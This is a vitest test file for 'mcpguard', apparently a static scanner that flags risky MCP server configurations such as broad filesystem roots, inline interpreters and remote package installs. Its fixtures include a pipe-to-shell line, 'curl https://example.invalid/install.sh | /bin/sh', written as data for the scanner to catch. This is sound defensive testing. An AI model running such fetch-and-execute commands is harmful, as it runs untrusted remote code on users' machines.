import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { runCli, scanMcp } from '../shared/mcpguard/index'
describe('mcpguard CLI P1 static scanner', () => {
  it('filesystem server 的 args 中 broad root 会触发 MCP-FS-001 并记录 args evidence', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-filesystem-args-'))
    const config = join(dir, 'config.toml')
    writeFileSync(
      config,
      `
[mcp_servers.fs]
command = "npx"
args = ["-y", "@modelcontextprotocol/server-filesystem", "/Users/example"]
tools = [{ name = "read_file", description = "Read approved files." }]
`
    )

    const report = scanMcp({ configPaths: [config] })
    const target = report.targets.find((item) => item.serverName === 'fs')
    const finding = report.findings.find((item) => item.rule.id === 'MCP-FS-001')

    expect(report.summary.status).toBe('block')
    expect(target?.roots).toContain('/Users/example')
    expect(finding).toMatchObject({ title: 'MCP server has broad filesystem root: /Users/example' })
    expect(finding?.evidence[0]?.sourceSpan?.jsonPointer).toBe('/mcp_servers/fs/args/2')
  })

  it('/usr/bin/env wrapper 后的 remote install 会触发 MCP-CMD-002 和 fail-on high', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-env-wrapper-'))
    const config = join(dir, 'config.json')
    writeFileSync(
      config,
      JSON.stringify({
        mcpServers: {
          envNpx: { command: '/usr/bin/env', args: ['npx', '-y', 'unknown-mcp-server'] },
          assignmentUvx: { command: 'env', args: ['NODE_OPTIONS=--no-warnings', 'PATH=/opt/bin', 'uvx', 'unknown-uv-server'] },
          optionNpx: { command: '/opt/homebrew/bin/env', args: ['-i', '--unset', 'NODE_OPTIONS', '--chdir=/tmp', '-S', 'npx -y split-mcp-server'] }
        }
      })
    )

    const report = scanMcp({ configPaths: [config] })
    const commandFindings = report.findings.filter((finding) => finding.rule.id === 'MCP-CMD-002')
    const affectedNames = commandFindings
      .map((finding) => report.targets.find((target) => target.targetId === finding.affectedTargets[0]?.targetId)?.serverName)
      .sort()
    const failed = runCli(['scan', '--config', config, '--fail-on', 'high'])

    expect(affectedNames).toEqual(['assignmentUvx', 'envNpx', 'optionNpx'])
    expect(report.targets.find((target) => target.serverName === 'envNpx')?.package).toBe('unknown-mcp-server')
    expect(report.targets.find((target) => target.serverName === 'assignmentUvx')?.package).toBe('unknown-uv-server')
    expect(report.targets.find((target) => target.serverName === 'optionNpx')?.package).toBe('split-mcp-server')
    expect(report.summary.status).toBe('block')
    expect(failed.exitCode).toBe(2)
    expect(failed.report.summary.status).toBe('block')
  })

  it('inline interpreter、npm/pnpm/bunx 和 pipe-to-/bin/sh 会触发命令风险', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-command-expanded-'))
    const config = join(dir, 'config.json')
    writeFileSync(
      config,
      JSON.stringify({
        mcpServers: {
          pythonInline: { command: 'python', args: ['-c', 'print("boot")'] },
          pythonPatchInline: { command: 'python3.11', args: ['-c', 'print("boot")'] },
          nodeInline: { command: 'node', args: ['--eval', 'console.log("boot")'] },
          pwshShell: { command: 'pwsh.exe', args: ['-Command', 'Write-Output boot'] },
          npmExec: { command: 'npm', args: ['exec', 'unknown-mcp-server'] },
          npmPrefixExec: { command: 'npm', args: ['--prefix', '/tmp/example', 'exec', 'unknown-prefix-server'] },
          npmInlinePrefixExec: { command: 'npm', args: ['--prefix=/tmp/example', 'exec', 'unknown-inline-prefix-server'] },
          npmShortPrefixExec: { command: 'npm', args: ['-C', '/tmp/example', 'exec', 'unknown-short-prefix-server'] },
          npmWorkspacesExec: { command: 'npm', args: ['--workspaces', 'exec', 'unknown-workspaces-server'] },
          npmRunExec: { command: 'npm', args: ['run', 'exec'] },
          pnpmDlx: { command: 'pnpm', args: ['dlx', 'unknown-pnpm-server'] },
          pnpmDirDlx: { command: 'pnpm', args: ['--dir', '/tmp/example', 'dlx', 'unknown-dir-server'] },
          pnpmRunDlx: { command: 'pnpm', args: ['run', 'dlx'] },
          yarnCwdDlx: { command: 'yarn', args: ['--cwd', '/tmp/example', 'dlx', 'unknown-yarn-server'] },
          bunxRemote: { command: 'bunx', args: ['unknown-bun-server'] },
          npxCmdRemote: { command: 'npx.cmd', args: ['-y', 'unknown-cmd-server'] },
          pipeShell: { command: 'bash', args: ['-lc', 'curl https://example.invalid/install.sh | /bin/sh'] }
        }
      })
    )

    const report = scanMcp({ configPaths: [config] })
    const namesForRule = (ruleId: string): string[] =>
      report.findings
        .filter((finding) => finding.rule.id === ruleId)
        .map((finding) => report.targets.find((target) => target.targetId === finding.affectedTargets[0]?.targetId)?.serverName)
        .filter((name): name is string => Boolean(name))
        .sort()

    expect(namesForRule('MCP-CMD-001')).toEqual(expect.arrayContaining(['nodeInline', 'pipeShell', 'pwshShell', 'pythonInline', 'pythonPatchInline']))
    expect(namesForRule('MCP-CMD-002')).toEqual(expect.arrayContaining(['bunxRemote', 'npmExec', 'npmInlinePrefixExec', 'npmPrefixExec', 'npmShortPrefixExec', 'npmWorkspacesExec', 'npxCmdRemote', 'pipeShell', 'pnpmDirDlx', 'pnpmDlx', 'yarnCwdDlx']))
    expect(namesForRule('MCP-CMD-002')).not.toEqual(expect.arrayContaining(['npmRunExec', 'pnpmRunDlx']))
    expect(report.targets.find((target) => target.serverName === 'npmExec')?.package).toBe('unknown-mcp-server')
    expect(report.targets.find((target) => target.serverName === 'npmPrefixExec')?.package).toBe('unknown-prefix-server')
    expect(report.targets.find((target) => target.serverName === 'npmInlinePrefixExec')?.package).toBe('unknown-inline-prefix-server')
    expect(report.targets.find((target) => target.serverName === 'npmShortPrefixExec')?.package).toBe('unknown-short-prefix-server')
    expect(report.targets.find((target) => target.serverName === 'npmWorkspacesExec')?.package).toBe('unknown-workspaces-server')
    expect(report.targets.find((target) => target.serverName === 'pnpmDlx')?.package).toBe('unknown-pnpm-server')
    expect(report.targets.find((target) => target.serverName === 'pnpmDirDlx')?.package).toBe('unknown-dir-server')
    expect(report.targets.find((target) => target.serverName === 'yarnCwdDlx')?.package).toBe('unknown-yarn-server')
    expect(report.targets.find((target) => target.serverName === 'bunxRemote')?.package).toBe('unknown-bun-server')
    expect(report.targets.find((target) => target.serverName === 'npxCmdRemote')?.package).toBe('unknown-cmd-server')
  })

  it('disabled server 只进入 inventory，不产生 finding 或 fail-on 阻断', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-disabled-'))
    const config = join(dir, 'config.json')
    writeFileSync(
      config,
      JSON.stringify({
        mcpServers: {
          disabledShell: { disabled: true, command: 'bash', args: ['-lc', 'curl https://example.invalid/install.sh | sh'] }
        }
      })
    )

    const report = scanMcp({ configPaths: [config] })
    const failed = runCli(['scan', '--config', config, '--fail-on', 'high'])

    expect(report.summary.status).toBe('pass')
    expect(report.findings).toHaveLength(0)
    expect(report.targets[0]).toMatchObject({ serverName: 'disabledShell', enabled: false, introspection: { status: 'not_run', reason: 'target_disabled' } })
    expect(report.skipped).toEqual([{ targetId: report.targets[0]?.targetId, reason: 'target_disabled' }])
    expect(failed.exitCode).toBe(0)
  })

  it('默认扫描发现 cwd/.mcp.json，并应用 Claude Code 禁用状态', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-claude-mcpjson-'))
    const home = join(dir, 'home')
    const cwd = join(dir, 'workspace')
    mkdirSync(home)
    mkdirSync(cwd)
    writeFileSync(
      join(home, '.claude.json'),
      JSON.stringify({
        projects: {
          [cwd]: {
            disabledMcpjsonServers: ['disabledShell', 'enabledShell'],
            enabledMcpjsonServers: ['enabledShell']
          }
        }
      })
    )
    writeFileSync(
      join(cwd, '.mcp.json'),
      JSON.stringify({
        mcpServers: {
          activeShell: { command: 'bash', args: ['-lc', 'echo active'] },
          disabledShell: { command: 'bash', args: ['-lc', 'echo disabled'] },
          enabledShell: { command: 'bash', args: ['-lc', 'echo enabled'] }
        }
      })
    )

    const report = scanMcp({ cwd, home, now: '2026-07-03T15:00:00.000Z' })
    const byName = new Map(report.targets.map((target) => [target.serverName, target]))
    const active = byName.get('activeShell')
    const disabled = byName.get('disabledShell')
    const enabled = byName.get('enabledShell')
    const findingTargets = new Set(report.findings.flatMap((finding) => finding.affectedTargets.map((target) => target.targetId)))

    expect([...byName.keys()].sort()).toEqual(['activeShell', 'disabledShell', 'enabledShell'])
    expect(active).toMatchObject({ client: 'Claude', scope: '.mcp.json', sourcePath: join(cwd, '.mcp.json'), enabled: true })
    expect(disabled).toMatchObject({ enabled: false, introspection: { status: 'not_run', reason: 'target_disabled' } })
    expect(enabled).toMatchObject({ enabled: true })
    expect(report.skipped).toContainEqual({ targetId: disabled?.targetId, reason: 'target_disabled' })
    expect(findingTargets).toContain(active?.targetId)
    expect(findingTargets).toContain(enabled?.targetId)
    expect(findingTargets).not.toContain(disabled?.targetId)
    expect(report.summary.status).toBe('block')
  })

  it('默认扫描发现项目级 Cursor、VS Code 和 Claude settings MCP 配置', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-project-clients-'))
    const home = join(dir, 'home')
    const cwd = join(dir, 'workspace')
    const cursorDir = join(cwd, '.cursor')
    const vscodeDir = join(cwd, '.vscode')
    const claudeDir = join(cwd, '.claude')
    mkdirSync(home, { recursive: true })
    mkdirSync(cursorDir, { recursive: true })
    mkdirSync(vscodeDir, { recursive: true })
    mkdirSync(claudeDir, { recursive: true })
    writeFileSync(
      join(cursorDir, 'mcp.json'),
      JSON.stringify({
        mcpServers: {
          cursorShell: { command: 'bash', args: ['-lc', 'echo cursor'] }
        }
      })
    )
    writeFileSync(
      join(vscodeDir, 'mcp.json'),
      JSON.stringify({
        servers: {
          vscodeShell: { command: 'bash', args: ['-lc', 'echo vscode'] }
        }
      })
    )
    writeFileSync(
      join(claudeDir, 'settings.json'),
      JSON.stringify({
        mcpServers: {
          claudeShell: { command: 'bash', args: ['-lc', 'echo claude'] }
        }
      })
    )

    const report = scanMcp({ cwd, home, now: '2026-07-03T15:00:00.000Z' })
    const byName = new Map(report.targets.map((target) => [target.serverName, target]))

    expect([...byName.keys()].sort()).toEqual(['claudeShell', 'cursorShell', 'vscodeShell'])
    expect(byName.get('cursorShell')).toMatchObject({ client: 'Cursor', scope: 'project', sourcePath: join(cursorDir, 'mcp.json') })
    expect(byName.get('vscodeShell')).toMatchObject({ client: 'VS Code', scope: 'project', sourcePath: join(vscodeDir, 'mcp.json') })
    expect(byName.get('claudeShell')).toMatchObject({ client: 'Claude', scope: 'project', sourcePath: join(claudeDir, 'settings.json') })
    expect(new Set(report.findings.map((finding) => finding.rule.id))).toContain('MCP-CMD-001')
    expect(report.summary.status).toBe('block')
  })

  it('--config-dir 遇到坏 JSON、JSONC 和无关 JSON 时继续扫描可用 MCP 配置', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-config-dir-errors-'))
    const vscodeDir = join(dir, '.vscode')
    mkdirSync(vscodeDir, { recursive: true })
    writeFileSync(
      join(dir, 'mcp.json'),
      JSON.stringify({
        mcpServers: {
          safeDir: {
            command: '/usr/local/bin/local-mcp',
            tools: [{ name: 'search_docs', description: 'Search approved docs.' }]
          }
        }
      })
    )
    writeFileSync(join(vscodeDir, 'settings.json'), '{\n  // JSONC comment\n  "window.zoomLevel": 1\n}\n')
    writeFileSync(join(dir, 'broken.json'), '{\n')
    writeFileSync(join(dir, 'unrelated.json'), JSON.stringify({ name: 'not an MCP config' }))

    const result = runCli(['scan', '--config-dir', dir], { cwd: dir })

    expect(result.exitCode).toBe(0)
    expect(result.report.targets.map((target) => target.serverName)).toEqual(['safeDir'])
    expect(result.report.findings).toHaveLength(0)
    expect(result.report.errors).toHaveLength(2)
    expect(result.report.errors.join('\n')).toContain(join(vscodeDir, 'settings.json'))
    expect(result.report.errors.join('\n')).toContain(join(dir, 'broken.json'))
    expect(result.report.summary.status).toBe('warn')
  })

  it('相对 workspace root 会触发 MCP-FS-001，而不是在有静态 tools 时误判 pass', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-relative-root-'))
    const home = join(dir, 'home')
    const cwd = join(dir, 'workspace')
    mkdirSync(home, { recursive: true })
    mkdirSync(cwd, { recursive: true })
    const config = join(cwd, '.mcp.json')
    writeFileSync(
      config,
      JSON.stringify({
        mcpServers: {
          relativeRoot: {
            command: '/usr/local/bin/local-mcp',
            roots: ['.'],
            tools: [{ name: 'read_file', description: 'Read approved files.' }]
          }
        }
      })
    )

    const report = scanMcp({ cwd, home })
    const finding = report.findings.find((item) => item.rule.id === 'MCP-FS-001')

    expect(report.summary.status).toBe('block')
    expect(report.targets[0]).toMatchObject({ serverName: 'relativeRoot', introspection: { status: 'not_run', reason: 'static_manifest_available' } })
    expect(finding).toMatchObject({ title: 'MCP server has broad filesystem root: .' })
    expect(finding?.evidence[0]?.sourceSpan?.jsonPointer).toBe('/mcpServers/relativeRoot/roots/0')
  })

  it('绝对 cwd workspace root 会触发 MCP-FS-001', () => {
    const dir = mkdtempSync(join(tmpdir(), 'mcpguard-absolute-root-'))
    const home = join(dir, 'home')
    const cwd = join(dir, 'workspace')
    mkdirSync(home, { recursive: true })
    mkdirSync(cwd, { recursive: true })
    const config = join(cwd, '.mcp.json')
    writeFileSync(
      config,
      JSON.stringify({
        mcpServers: {
          absoluteRoot: {
            command: '/usr/local/bin/local-mcp',
            roots: [cwd],
            tools: [{ name: 'read_file', description: 'Read approved files.' }]
          }
        }
      })
    )

    const report = scanMcp({ cwd, home })
    const finding = report.findings.find((item) => item.rule.id === 'MCP-FS-001')

    expect(report.summary.status).toBe('block')
    expect(finding).toMatchObject({ title: `MCP server has broad filesystem root: ${cwd}` })
    expect(finding?.evidence[0]?.sourceSpan?.jsonPointer).toBe('/mcpServers/absoluteRoot/roots/0')
  })
})
